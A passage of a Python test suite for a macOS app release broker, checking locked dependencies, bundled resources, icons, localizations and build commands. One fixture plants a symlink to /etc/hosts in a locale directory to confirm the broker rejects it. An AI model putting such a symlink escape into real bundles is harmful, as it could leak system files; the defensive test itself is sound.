            workspace_lock.write_text('{"pins": [], "version": 3}', encoding="utf-8")
            work = Path(temporary) / "work"
            work.mkdir()
            with mock.patch.object(broker, "run", side_effect=fake_run):
                broker.build_openlens(source, work, profile, "1.2.3", "42")
            self.assertEqual(
                workspace_lock.read_bytes(),
                broker.safe_profile_path(profile["dependency_lock"]).read_bytes(),
            )

        self.assertEqual(len(calls), 2)
        resolve, build = calls
        self.assertIn("-resolvePackageDependencies", resolve)
        for command in calls:
            self.assertEqual(command[0], "xcodebuild")
            self.assertIn("-onlyUsePackageVersionsFromResolvedFile", command)
        self.assertIn("build", build)
        self.assertIn(f"DEVELOPMENT_TEAM={profile['team_id']}", build)

    def test_openlens_declares_no_resource_bundles(self) -> None:
        # OpenCamraHub (profile openlens) dropped AppUpdater: a sandboxed app
        # cannot install its own updates, so nothing embeds its resource bundle.
        profile = broker.get_profile("openlens")
        self.assertNotIn("nested_resource_bundles", profile)
        lock = json.loads(broker.safe_profile_path(profile["dependency_lock"]).read_text())
        self.assertEqual(
            {pin["identity"]: pin["state"]["revision"] for pin in lock["pins"]},
            {
                "appupdater": "4826e7205ed0159347de84b19960f4ba0e535504",
                "version": "3043fcd2a50375db76d89ff206a612471833d1c2",
            },
        )

    def test_openpromptr_declares_only_the_appupdater_resource_bundle(self) -> None:
        profile = broker.get_profile("openpromptr")
        self.assertEqual(
            profile["nested_resource_bundles"],
            [{"path": "Contents/Resources/AppUpdater_AppUpdater.bundle"}],
        )
        lock = json.loads(broker.safe_profile_path(profile["dependency_lock"]).read_text())
        self.assertEqual(
            {pin["identity"]: pin["state"]["revision"] for pin in lock["pins"]},
            {
                "appupdater": "4826e7205ed0159347de84b19960f4ba0e535504",
                "version": "3043fcd2a50375db76d89ff206a612471833d1c2",
                # Swifter (the local control API's HTTP layer, issue #4) has no
                # resource bundle of its own -- it's compiled straight into
                # the executable -- so it's pinned here but not above.
                "swifter": "9483a5d459b45c3ffd059f7b55f9638e268632fd",
            },
        )

    def menu_bar_source(
        self, root: Path, profile: dict, lock: str, *, icon: str | None = None
    ) -> Path:
        product = profile["executable"]
        source = root / "source"
        (source / "Sources" / product).mkdir(parents=True)
        (source / "Package.resolved").write_text(lock, encoding="utf-8")
        info: dict = {"CFBundleIdentifier": profile["bundle_identifier"], "LSUIElement": True}
        if icon is not None:
            # A source repository that ships an icon names it in its own Info.plist;
            # the broker only copies the file the profile points at.
            info["CFBundleIconFile"] = Path(icon).stem
            path = source / icon
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(b"icns" + b"\x00" * 60)
        with (source / "Sources" / product / "Info.plist").open("wb") as handle:
            plistlib.dump(info, handle)
        return source

    def openwritr_source(self, root: Path, profile: dict, lock: str) -> Path:
        source = root / "source"
        (source / "Resources").mkdir(parents=True)
        (source / "Sources/OpenWritr/Resources").mkdir(parents=True)
        (source / ".build/checkouts/AppUpdater").mkdir(parents=True)
        (source / ".build/checkouts/FluidAudio").mkdir(parents=True)
        (source / ".build/checkouts/Version").mkdir(parents=True)
        (source / "Package.resolved").write_text(lock, encoding="utf-8")
        (source / "Resources/AppIcon.icns").write_bytes(b"icns" + b"\x00" * 60)
        (source / "Sources/OpenWritr/Resources/cleanup-prompt-profiles.json").write_text(
            "{}", encoding="utf-8"
        )
        (source / "LICENSE").write_text("OpenWritr", encoding="utf-8")
        (source / "THIRD_PARTY_NOTICES.md").write_text("Notices", encoding="utf-8")
        (source / ".build/checkouts/AppUpdater/LICENSE.md").write_text(
            "AppUpdater", encoding="utf-8"
        )
        (source / ".build/checkouts/FluidAudio/LICENSE").write_text(
            "FluidAudio", encoding="utf-8"
        )
        (source / ".build/checkouts/Version/LICENSE").write_text(
            "Version", encoding="utf-8"
        )
        with (source / "Info.plist").open("wb") as handle:
            plistlib.dump(
                {
                    "CFBundleIdentifier": profile["bundle_identifier"],
                    "CFBundleShortVersionString": "0.0.0",
                    "CFBundleVersion": "0.0.0",
                    "LSUIElement": True,
                },
                handle,
            )
        return source

    def fake_openwritr_build(self, root: Path, calls: list):  # type: ignore[no-untyped-def]
        def build(source, product, require_lock, developer_dir=None):  # type: ignore[no-untyped-def]
            calls.append((product, require_lock, developer_dir))
            bin_dir = root / "bin"
            bundle = bin_dir / "AppUpdater_AppUpdater.bundle"
            bundle.mkdir(parents=True)
            (bundle / "tuf-root.json").write_text("{}", encoding="utf-8")
            (bin_dir / product).write_bytes(b"binary")
            return bin_dir / product

        return build

    def test_openwritr_builds_reviewed_release_layout(self) -> None:
        profile = broker.get_profile("openwritr")
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
            source = self.openwritr_source(root, profile, lock)
            work = root / "work"
            work.mkdir()
            calls: list = []
            xcode = Path("/Applications/Xcode_26.3.app/Contents/Developer")
            with (
                mock.patch.object(
                    broker, "swift_build", side_effect=self.fake_openwritr_build(root, calls)
                ),
                mock.patch.object(
                    broker, "find_xcode_developer_dir", return_value=xcode
                ) as find_xcode,
                mock.patch.object(broker, "require_foundation_models_link") as link_guard,
            ):
                app = broker.assemble_openwritr(source, work, profile, "1.7.0")
            find_xcode.assert_called_once_with(26)
            link_guard.assert_called_once_with(root / "bin" / "OpenWritr")
            self.assertEqual(calls, [("OpenWritr", True, xcode)])
            resources = app / "Contents/Resources"
            self.assertTrue((resources / "AppIcon.icns").is_file())
            self.assertTrue(
                (resources / "AppUpdater_AppUpdater.bundle/tuf-root.json").is_file()
            )
            self.assertEqual(
                (resources / "cleanup-prompt-profiles.json").read_text(), "{}"
            )
            self.assertEqual(
                sorted(path.name for path in (resources / "Licenses").iterdir()),
                [
                    "AppUpdater-LICENSE.txt",
                    "FluidAudio-LICENSE.txt",
                    "OpenWritr-LICENSE.txt",
                    "THIRD_PARTY_NOTICES.md",
                    "Version-LICENSE.txt",
                ],
            )
            with (app / "Contents/Info.plist").open("rb") as handle:
                info = plistlib.load(handle)
            self.assertEqual(info["CFBundleShortVersionString"], "1.7.0")
            self.assertEqual(info["CFBundleVersion"], "1.7.0")
            self.assertEqual(info["CFBundleIconFile"], "AppIcon")
            self.assertTrue(info["LSUIElement"])

    def test_openwritr_rejects_an_unreviewed_or_mutated_lock(self) -> None:
        profile = broker.get_profile("openwritr")
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            source = self.openwritr_source(root, profile, '{"pins": [], "version": 3}')
            work = root / "work"
            work.mkdir()
            with mock.patch.object(
                broker, "swift_build", side_effect=AssertionError("must not build")
            ):
                with self.assertRaises(broker.BrokerError):
                    broker.assemble_openwritr(source, work, profile, "1.7.0")

        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
            source = self.openwritr_source(root, profile, lock)
            work = root / "work"
            work.mkdir()

            def mutate_lock(source_arg, product, require_lock, developer_dir=None):  # type: ignore[no-untyped-def]
                (source_arg / "Package.resolved").write_text(
                    '{"pins": [], "version": 3}', encoding="utf-8"
                )
                return self.fake_openwritr_build(root, [])(
                    source_arg, product, require_lock, developer_dir
                )

            with (
                mock.patch.object(broker, "swift_build", side_effect=mutate_lock),
                mock.patch.object(
                    broker, "find_xcode_developer_dir", return_value=Path("/xcode26")
                ),
                mock.patch.object(broker, "require_foundation_models_link") as link_guard,
            ):
                with self.assertRaisesRegex(broker.BrokerError, "changed during compilation"):
                    broker.assemble_openwritr(source, work, profile, "1.7.0")
            link_guard.assert_not_called()

    def test_openwritr_requires_xcode_26_and_a_foundation_models_link(self) -> None:
        profile = broker.get_profile("openwritr")
        self.assertEqual(profile["xcode_major_version"], 26)
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
            source = self.openwritr_source(root, profile, lock)
            work = root / "work"
            work.mkdir()
            with (
                mock.patch.object(
                    broker, "swift_build", side_effect=self.fake_openwritr_build(root, [])
                ),
                mock.patch.object(
                    broker, "find_xcode_developer_dir", return_value=Path("/xcode26")
                ),
                mock.patch.object(
                    broker,
                    "require_foundation_models_link",
                    side_effect=broker.BrokerError("compiled without FoundationModels"),
                ),
            ):
                with self.assertRaisesRegex(broker.BrokerError, "FoundationModels"):
                    broker.assemble_openwritr(source, work, profile, "1.7.0")
            self.assertFalse((work / "OpenWritr.app").exists())

    def fake_swift_build(self, root: Path, profile: dict, calls: list):  # type: ignore[no-untyped-def]
        def build(source, product, require_lock):  # type: ignore[no-untyped-def]
            calls.append((product, require_lock))
            bin_dir = root / "bin"
            bundle = bin_dir / "AppUpdater_AppUpdater.bundle"
            bundle.mkdir(parents=True, exist_ok=True)
            (bundle / "tuf-root.json").write_text("{}", encoding="utf-8")
            (bin_dir / product).write_bytes(b"binary")
            return bin_dir / product

        return build

    def test_menu_bar_apps_build_from_the_reviewed_lock_and_ship_the_updater_bundle(self) -> None:
        for name in ("opendefendrwatchr", "openzombr", "openzonr"):
            with self.subTest(profile=name), tempfile.TemporaryDirectory() as temporary:
                profile = broker.get_profile(name)
                root = Path(temporary)
                lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
                # Only a profile that declares `app_icon` needs one in its checkout.
                source = self.menu_bar_source(root, profile, lock, icon=profile.get("app_icon"))
                work = root / "work"
                work.mkdir()
                calls: list = []
                with mock.patch.object(
                    broker, "swift_build", side_effect=self.fake_swift_build(root, profile, calls)
                ):
                    app = broker.assemble_menu_bar_swiftpm(source, work, profile, "1.2.3")
                self.assertEqual(calls, [(profile["executable"], True)])
                self.assertTrue(
                    (app / "Contents/Resources/AppUpdater_AppUpdater.bundle/tuf-root.json").is_file()
                )
                with (app / "Contents" / "Info.plist").open("rb") as handle:
                    info = plistlib.load(handle)
                self.assertEqual(info["CFBundleShortVersionString"], "1.2.3")

    def test_menu_bar_apps_reject_an_unreviewed_lock(self) -> None:
        for name in ("opendefendrwatchr", "openzombr", "openzonr"):
            with self.subTest(profile=name), tempfile.TemporaryDirectory() as temporary:
                profile = broker.get_profile(name)
                root = Path(temporary)
                source = self.menu_bar_source(root, profile, '{"pins": [], "version": 3}')
                work = root / "work"
                work.mkdir()
                with mock.patch.object(
                    broker, "swift_build", side_effect=AssertionError("must not build")
                ):
                    with self.assertRaises(broker.BrokerError):
                        broker.assemble_menu_bar_swiftpm(source, work, profile, "1.2.3")

    def test_openzonr_declares_the_lock_the_updater_bundle_and_the_updater_asset(self) -> None:
        profile = broker.get_profile("openzonr")
        self.assertEqual(profile["build_adapter"], "openzonr-swiftpm")
        self.assertEqual(profile["dependency_lock"], "locks/openzonr-Package.resolved")
        self.assertEqual(
            profile["nested_resource_bundles"],
            [{"path": "Contents/Resources/AppUpdater_AppUpdater.bundle"}],
        )
        # The SwiftPM product is OpenZonrApp while the bundle is OpenZonr.app, so the
        # adapter reads Sources/OpenZonrApp/Info.plist and names the Mach-O accordingly.
        self.assertEqual(profile["executable"], "OpenZonrApp")
        self.assertEqual(profile["bundle_name"], "OpenZonr.app")
        self.assertEqual(profile["bundle_identifier"], "com.trsdn.openzonr")
        # AppUpdater only accepts an asset named exactly <repo>-<semver>.dmg, so it is a
        # copy of the notarized DMG rather than a second build.
        self.assertIn(
            {
                "type": "dmg",
                "name": "OpenZonr-{version}.dmg",
                "copy_of": "OpenZonr-v{version}-macOS-arm64.dmg",
            },
            profile["artifacts"],
        )
        lock = json.loads(broker.safe_profile_path(profile["dependency_lock"]).read_text())
        self.assertEqual(
            {pin["identity"]: pin["state"]["revision"] for pin in lock["pins"]},
            {
                "appupdater": "4826e7205ed0159347de84b19960f4ba0e535504",
                "version": "3043fcd2a50375db76d89ff206a612471833d1c2",
            },
        )

    def test_a_menu_bar_profile_that_declares_an_app_icon_ships_it(self) -> None:
        # OpenZonr's Info.plist names an icon the SwiftPM build never puts in the
        # bundle, so without this the release would show a generic icon.
        with tempfile.TemporaryDirectory() as temporary:
            profile = broker.get_profile("openzonr")
            root = Path(temporary)
            lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
            source = self.menu_bar_source(root, profile, lock, icon=profile["app_icon"])
            work = root / "work"
            work.mkdir()
            with mock.patch.object(
                broker, "swift_build", side_effect=self.fake_swift_build(root, profile, [])
            ):
                app = broker.assemble_menu_bar_swiftpm(source, work, profile, "1.2.3")
            icon = app / "Contents" / "Resources" / "AppIcon.icns"
            self.assertTrue(icon.is_file())
            self.assertEqual(icon.read_bytes(), (source / profile["app_icon"]).read_bytes())
            with (app / "Contents" / "Info.plist").open("rb") as handle:
                self.assertEqual(plistlib.load(handle)["CFBundleIconFile"], "AppIcon")

    def test_a_menu_bar_profile_without_an_app_icon_ships_none(self) -> None:
        # The field is optional, and the two siblings that omit it must assemble
        # exactly as they did before it existed.
        for name in ("opendefendrwatchr", "openzombr"):
            with self.subTest(profile=name), tempfile.TemporaryDirectory() as temporary:
                profile = broker.get_profile(name)
                self.assertNotIn("app_icon", profile)
                root = Path(temporary)
                lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
                source = self.menu_bar_source(root, profile, lock)
                work = root / "work"
                work.mkdir()
                with mock.patch.object(
                    broker, "swift_build", side_effect=self.fake_swift_build(root, profile, [])
                ):
                    app = broker.assemble_menu_bar_swiftpm(source, work, profile, "1.2.3")
                resources = app / "Contents" / "Resources"
                self.assertEqual(sorted(resources.glob("*.icns")), [])

    def test_openzonr_declares_the_source_icon(self) -> None:
        self.assertEqual(broker.get_profile("openzonr")["app_icon"], "Resources/AppIcon.icns")

    def test_openzonr_entitlements_stay_empty(self) -> None:
        # Accessibility is a TCC grant, not an entitlement, so the broker signs OpenZonr
        # with no entitlements at all, exactly like its menu bar siblings.
        profile = broker.get_profile("openzonr")
        with broker.safe_profile_path(profile["entitlements"]).open("rb") as handle:
            self.assertEqual(plistlib.load(handle), {})

    def test_openswitchr_declares_the_lock_the_updater_bundle_and_the_updater_asset(self) -> None:
        profile = broker.get_profile("openswitchr")
        self.assertEqual(
            profile["nested_resource_bundles"],
            [{"path": "Contents/Resources/AppUpdater_AppUpdater.bundle"}],
        )
        # AppUpdater only accepts an asset named exactly <repo>-<semver>.dmg, so it is a
        # copy of the notarized DMG rather than a second build.
        self.assertIn(
            {
                "type": "dmg",
                "name": "OpenSwitchr-{version}.dmg",
                "copy_of": "OpenSwitchr-v{version}-macOS-arm64.dmg",
            },
            profile["artifacts"],
        )
        lock = json.loads(broker.safe_profile_path(profile["dependency_lock"]).read_text())
        self.assertEqual(
            {pin["identity"]: pin["state"]["revision"] for pin in lock["pins"]},
            {
                "appupdater": "4826e7205ed0159347de84b19960f4ba0e535504",
                "version": "3043fcd2a50375db76d89ff206a612471833d1c2",
            },
        )

    def openswitchr_source(self, root: Path, profile: dict, lock: str) -> Path:
        source = root / "source"
        source.mkdir(parents=True)
        (source / "Package.resolved").write_text(lock, encoding="utf-8")
        with (source / "Info.plist").open("wb") as handle:
            plistlib.dump({"CFBundleIdentifier": profile["bundle_identifier"]}, handle)
        (source / "THIRD_PARTY_NOTICES.txt").write_text("notices", encoding="utf-8")
        (source / "LICENSE").write_text("MIT", encoding="utf-8")
        (source / "Resources").mkdir()
        (source / "Resources" / "AppIcon.icns").write_bytes(b"icns")
        return source

    def fake_openswitchr_build(self, root: Path, calls: list, *, symlink: bool = False):  # type: ignore[no-untyped-def]
        def build(source, product, require_lock):  # type: ignore[no-untyped-def]
            calls.append((product, require_lock))
            bin_dir = root / "bin"
            updater = bin_dir / "AppUpdater_AppUpdater.bundle"
            updater.mkdir(parents=True, exist_ok=True)
            (updater / "tuf-root.json").write_text("{}", encoding="utf-8")
            # SwiftPM lays a resource bundle out either flat or under Contents/Resources
            # depending on the build system; the adapter has to cope with both.
            app_bundle = bin_dir / "OpenSwitchr_OpenSwitchr.bundle" / "Contents" / "Resources"
            (app_bundle / "de.lproj").mkdir(parents=True, exist_ok=True)
            (app_bundle / "de.lproj" / "Localizable.strings").write_text("a", encoding="utf-8")
            (app_bundle / "en.lproj").mkdir(exist_ok=True)
            (app_bundle / "en.lproj" / "Localizable.stringsdict").write_text("b", encoding="utf-8")
            ui_bundle = bin_dir / "OpenSwitchr_OpenSwitchrUI.bundle"
            (ui_bundle / "de.lproj").mkdir(parents=True, exist_ok=True)
            (ui_bundle / "de.lproj" / "UI.strings").write_text("c", encoding="utf-8")
            if symlink:
                (ui_bundle / "de.lproj" / "escape").symlink_to("/etc/hosts")
            (bin_dir / product).write_bytes(b"binary")
            return bin_dir / product

        return build

    def test_openswitchr_builds_from_the_reviewed_lock_and_ships_updater_locales_and_notices(
        self,
    ) -> None:
        profile = broker.get_profile("openswitchr")
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
            source = self.openswitchr_source(root, profile, lock)
            work = root / "work"
            work.mkdir()
            calls: list = []
            with mock.patch.object(
                broker, "swift_build", side_effect=self.fake_openswitchr_build(root, calls)
            ):
                app = broker.assemble_openswitchr(source, work, profile, "1.2.3")
            self.assertEqual(calls, [("OpenSwitchr", True)])
            resources = app / "Contents" / "Resources"
            self.assertTrue((resources / "AppUpdater_AppUpdater.bundle" / "tuf-root.json").is_file())
            # Both modules' tables land in one lproj, merged rather than overwritten.
            self.assertTrue((resources / "de.lproj" / "Localizable.strings").is_file())
            self.assertTrue((resources / "de.lproj" / "UI.strings").is_file())
            self.assertTrue((resources / "en.lproj" / "Localizable.stringsdict").is_file())
            with (app / "Contents" / "Info.plist").open("rb") as handle:
                stamped = plistlib.load(handle)
            # The icon is copied in and named by the plist, or the app shows a generic one.
            self.assertEqual((resources / "AppIcon.icns").read_bytes(), b"icns")
            self.assertEqual(stamped["CFBundleIconFile"], "AppIcon")
            # The version comes from the release tag, never from the source Info.plist.
            self.assertEqual(stamped["CFBundleShortVersionString"], "1.2.3")
            self.assertEqual(stamped["CFBundleVersion"], "1.2.3")
            self.assertEqual((resources / "THIRD_PARTY_NOTICES.txt").read_text(), "notices")
            self.assertEqual((resources / "LICENSE").read_text(), "MIT")
            # The localized resources are not shipped as nested bundles: the app resolves
            # strings against its main bundle, and an undeclared nested bundle is refused.
            self.assertFalse((resources / "OpenSwitchr_OpenSwitchr.bundle").exists())
            self.assertFalse((resources / "OpenSwitchr_OpenSwitchrUI.bundle").exists())

    def test_openswitchr_rejects_an_unreviewed_lock(self) -> None:
        profile = broker.get_profile("openswitchr")
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            source = self.openswitchr_source(root, profile, '{"pins": [], "version": 3}')
            work = root / "work"
            work.mkdir()
            with mock.patch.object(
                broker, "swift_build", side_effect=AssertionError("must not build")
            ):
                with self.assertRaises(broker.BrokerError):
                    broker.assemble_openswitchr(source, work, profile, "1.2.3")

    def test_openswitchr_compiles_catalogs_when_the_toolchain_only_copies_them(self) -> None:
        profile = broker.get_profile("openswitchr")
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
            source = self.openswitchr_source(root, profile, lock)
            work = root / "work"
            work.mkdir()

            def build(source_arg, product, require_lock):  # type: ignore[no-untyped-def]
                bin_dir = root / "bin"
                bundle = bin_dir / "OpenSwitchr_OpenSwitchr.bundle"
                bundle.mkdir(parents=True, exist_ok=True)
                (bundle / "Localizable.xcstrings").write_text("{}", encoding="utf-8")
                (bin_dir / "AppUpdater_AppUpdater.bundle").mkdir(exist_ok=True)
                (bin_dir / product).write_bytes(b"binary")
                return bin_dir / product

            compiled: list = []

            def fake_run(command, **kwargs):  # type: ignore[no-untyped-def]
                compiled.append(command)
                out = Path(command[command.index("--output-directory") + 1])
                (out / "de.lproj").mkdir(parents=True, exist_ok=True)
                (out / "de.lproj" / "Localizable.strings").write_text("x", encoding="utf-8")

            with mock.patch.object(broker, "swift_build", side_effect=build), mock.patch.object(
                broker, "run", side_effect=fake_run
            ):
                app = broker.assemble_openswitchr(source, work, profile, "1.2.3")
            self.assertEqual(len(compiled), 1)
            self.assertEqual(compiled[0][:3], ["xcrun", "xcstringstool", "compile"])
            self.assertTrue((app / "Contents" / "Resources" / "de.lproj" / "Localizable.strings").is_file())

    def test_openswitchr_refuses_to_ship_without_a_german_localization(self) -> None:
        profile = broker.get_profile("openswitchr")
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
            source = self.openswitchr_source(root, profile, lock)
            work = root / "work"
            work.mkdir()

            def build(source_arg, product, require_lock):  # type: ignore[no-untyped-def]
                bin_dir = root / "bin"
                (bin_dir / "OpenSwitchr_OpenSwitchr.bundle").mkdir(parents=True, exist_ok=True)
                (bin_dir / "AppUpdater_AppUpdater.bundle").mkdir(exist_ok=True)
                (bin_dir / product).write_bytes(b"binary")
                return bin_dir / product

            with mock.patch.object(broker, "swift_build", side_effect=build):
                with self.assertRaises(broker.BrokerError):
                    broker.assemble_openswitchr(source, work, profile, "1.2.3")

    def test_openswitchr_refuses_a_symlink_hidden_in_a_locale_directory(self) -> None:
        profile = broker.get_profile("openswitchr")
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
            source = self.openswitchr_source(root, profile, lock)
            work = root / "work"
            work.mkdir()
            with mock.patch.object(
                broker,
                "swift_build",
                side_effect=self.fake_openswitchr_build(root, [], symlink=True),
            ):
                with self.assertRaises(broker.BrokerError):
                    broker.assemble_openswitchr(source, work, profile, "1.2.3")

    def openpromptr_source(self, root: Path, profile: dict, lock: str) -> Path:
        # Unlike the menu-bar apps, OpenPromptr keeps its Info.plist at Config/
        # rather than Sources/<product>/, and it is a regular windowed app, so its
        # fixture carries no LSUIElement key.
        source = root / "source"
        (source / "Config").mkdir(parents=True)
        (source / "Resources").mkdir(parents=True)
        (source / "Package.resolved").write_text(lock, encoding="utf-8")
        with (source / "Config" / "Info.plist").open("wb") as handle:
            plistlib.dump({"CFBundleIdentifier": profile["bundle_identifier"]}, handle)
        (source / "Resources" / "AppIcon.icns").write_bytes(b"icon")
        return source

    def test_openpromptr_builds_from_the_reviewed_lock_and_ships_the_updater_bundle(
        self,
    ) -> None:
        profile = broker.get_profile("openpromptr")
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            lock = broker.safe_profile_path(profile["dependency_lock"]).read_text()
            source = self.openpromptr_source(root, profile, lock)
            work = root / "work"
            work.mkdir()
            calls: list = []
            with mock.patch.object(
                broker, "swift_build", side_effect=self.fake_swift_build(root, profile, calls)
            ):
                app = broker.assemble_openpromptr(source, work, profile, "1.2.3", "42")
            self.assertEqual(calls, [(profile["executable"], True)])
            self.assertTrue(
                (app / "Contents/Resources/AppUpdater_AppUpdater.bundle/tuf-root.json").is_file()
            )
            self.assertTrue((app / "Contents/Resources/AppIcon.icns").is_file())
            with (app / "Contents" / "Info.plist").open("rb") as handle:
                info = plistlib.load(handle)
            self.assertEqual(info["CFBundleShortVersionString"], "1.2.3")
            self.assertEqual(info["CFBundleVersion"], "42")

    def test_openpromptr_rejects_an_unreviewed_lock(self) -> None:
        profile = broker.get_profile("openpromptr")
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            source = self.openpromptr_source(root, profile, '{"pins": [], "version": 3}')
            work = root / "work"
            work.mkdir()
            with mock.patch.object(
                broker, "swift_build", side_effect=AssertionError("must not build")
            ):
                with self.assertRaises(broker.BrokerError):
                    broker.assemble_openpromptr(source, work, profile, "1.2.3", "42")

    def test_spacemender_build_requires_the_committed_project(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            source = Path(temporary) / "source"
            source.mkdir(parents=True)
            work = Path(temporary) / "work"
            work.mkdir()
            with self.assertRaises(broker.BrokerError):
                broker.build_spacemender(
                    source, work, broker.get_profile("spacemender"), "1.2.3", "42"
                )

    def test_openconnct_builds_the_committed_makefile(self) -> None:
        profile = broker.get_profile("openconnct")
        calls: list[list[str]] = []

        def fake_run(command, **kwargs):  # type: ignore[no-untyped-def]
            calls.append(command)
            return subprocess.CompletedProcess(command, 0, "", "")

        with tempfile.TemporaryDirectory() as temporary:
            source = Path(temporary) / "source"
            source.mkdir(parents=True)
            (source / "Makefile").write_text("build:\n\ttrue\n", encoding="utf-8")
            (source / "Update").mkdir()
            (source / "Update" / "Package.resolved").write_bytes(
                broker.safe_profile_path(profile["dependency_lock"]).read_bytes()
            )
            work = Path(temporary) / "work"
            work.mkdir()
            app = work / "dist" / profile["bundle_name"] / "Contents"
            app.mkdir(parents=True)
            with (app / "Info.plist").open("wb") as handle:
                plistlib.dump(
                    {"CFBundleShortVersionString": "0.0.0", "CFBundleVersion": "0"}, handle
                )
            with mock.patch.object(broker, "run", side_effect=fake_run):
                built = broker.build_openconnct(source, work, profile, "1.2.3", "42")

            self.assertEqual(built, work / "dist" / profile["bundle_name"])
            with (built / "Contents" / "Info.plist").open("rb") as handle:
                stamped = plistlib.load(handle)

        self.assertEqual(len(calls), 2, "a strict package resolve, then a single make")
        resolve, command = calls
        self.assertEqual(resolve[:2], ["swift", "package"])
        self.assertIn("--only-use-versions-from-resolved-file", resolve)
        self.assertEqual(resolve[-1], "resolve")
        self.assertEqual(command[0], "make")
        self.assertIn("embed-driver", command)
        self.assertIn("UNIVERSAL=1", command)
        self.assertTrue(any(part.startswith("DIST_DIR=") for part in command))
        self.assertEqual(stamped["CFBundleShortVersionString"], "1.2.3")
        self.assertEqual(stamped["CFBundleVersion"], "42")

    def _openlabelr_source(self, root: Path, lock: bytes | None = None) -> Path:
        profile = broker.get_profile("openlabelr")
        source = root / "source"
        (source / "apple").mkdir(parents=True)
        (source / "assets").mkdir()
        (source / "Cargo.toml").write_text('[package]\nname = "openlabelr"\n', encoding="utf-8")
        (source / "Cargo.lock").write_bytes(
            broker.safe_profile_path(profile["dependency_lock"]).read_bytes() if lock is None else lock
        )
        (source / "apple" / "openlabelr-apple.swift").write_text("// apple\n", encoding="utf-8")
        (source / "apple" / "openlabelr-pdf.swift").write_text("// pdf\n", encoding="utf-8")
        (source / "assets" / "OpenLabelr.icns").write_bytes(b"icns" + b"\0" * 16)
        with (source / "assets" / "Info.plist").open("wb") as handle:
            plistlib.dump(
                {
                    "CFBundleIdentifier": "app.openlabelr",
                    "CFBundleIconFile": "OpenLabelr",
                    "CFBundleShortVersionString": "__VERSION__",
                    "CFBundleVersion": "__VERSION__",
                    "LSMinimumSystemVersion": "11.0",
                    "NSLocalNetworkUsageDescription": "kept",
                },
                handle,
            )
        return source

    def test_openlabelr_builds_with_cargo_from_the_reviewed_lock(self) -> None:
        profile = broker.get_profile("openlabelr")
        developer_dir = Path("/Applications/Xcode_26.3.app/Contents/Developer")
        calls: list[tuple[list[str], dict | None]] = []

        def fake_run(command, **kwargs):  # type: ignore[no-untyped-def]
            calls.append((command, kwargs.get("env")))
            if command[:2] == ["cargo", "build"]:
                target = Path(command[command.index("--target-dir") + 1])
                binary = target / "aarch64-apple-darwin" / "release" / "openlabelr"
                binary.parent.mkdir(parents=True)
                binary.write_bytes(b"main")
            if command[0] == "swiftc":
                Path(command[command.index("-o") + 1]).write_bytes(b"helper")
            stdout = "/System/Library/Frameworks/FoundationModels.framework/FoundationModels" if command[0] == "otool" else ""
            return subprocess.CompletedProcess(command, 0, stdout, "")

        with tempfile.TemporaryDirectory() as temporary:
            source = self._openlabelr_source(Path(temporary))
            work = Path(temporary) / "work"
            work.mkdir()
            with (
                mock.patch.object(broker, "require_tools"),
                mock.patch.object(broker, "find_xcode_developer_dir", return_value=developer_dir),
                mock.patch.object(broker, "run", side_effect=fake_run),
            ):
                built = broker.build_openlabelr(source, work, profile, "1.2.3")

            self.assertEqual(built, work / "OpenLabelr.app")
            macos = built / "Contents" / "MacOS"
            self.assertEqual(
                sorted(path.name for path in macos.iterdir()),
                ["openlabelr", "openlabelr-apple", "openlabelr-pdf"],
            )
            self.assertTrue((built / "Contents" / "Resources" / "OpenLabelr.icns").is_file())
            with (built / "Contents" / "Info.plist").open("rb") as handle:
                info = plistlib.load(handle)
            self.assertFalse((source / "target").exists(), "the checkout stays pristine")

        fetch, build, apple, pdf, otool = (command for command, _ in calls)
        self.assertEqual(fetch[:3], ["cargo", "fetch", "--locked"])
        self.assertEqual(build[:2], ["cargo", "build"])
        for flag in ("--release", "--locked", "--offline"):
            self.assertIn(flag, build)
        self.assertEqual(build[build.index("--target") + 1], "aarch64-apple-darwin")
        # cargo runs with the job's own environment; see the adapter for why no
        # deployment target is forced on it.
        self.assertIsNone(calls[1][1])
        # Each helper names its own deployment target; swiftc would otherwise stamp
        # the runner's macOS and the helper would not start anywhere older.
        self.assertEqual(apple[apple.index("-target") + 1], "arm64-apple-macos26.0")
        self.assertIn("-parse-as-library", apple)
        self.assertEqual(pdf[pdf.index("-target") + 1], "arm64-apple-macos14.0")
        for _, env in calls[2:4]:
            self.assertEqual(env["DEVELOPER_DIR"], str(developer_dir))
        self.assertEqual(otool[:2], ["otool", "-L"])
        self.assertEqual(info["CFBundleShortVersionString"], "1.2.3")
        self.assertEqual(info["CFBundleVersion"], "1.2.3")
        self.assertEqual(info["LSMinimumSystemVersion"], "14.0")
        self.assertEqual(info["CFBundleExecutable"], "openlabelr")
        self.assertEqual(info["NSLocalNetworkUsageDescription"], "kept")

    def test_openlabelr_build_rejects_an_unreviewed_cargo_lock(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            source = self._openlabelr_source(Path(temporary), lock=b"version = 4\n")
            work = Path(temporary) / "work"
            work.mkdir()
            with (
                mock.patch.object(broker, "require_tools"),
                mock.patch.object(broker, "run", side_effect=AssertionError("must not build")),
                self.assertRaisesRegex(broker.BrokerError, "reviewed broker dependency lock"),
            ):
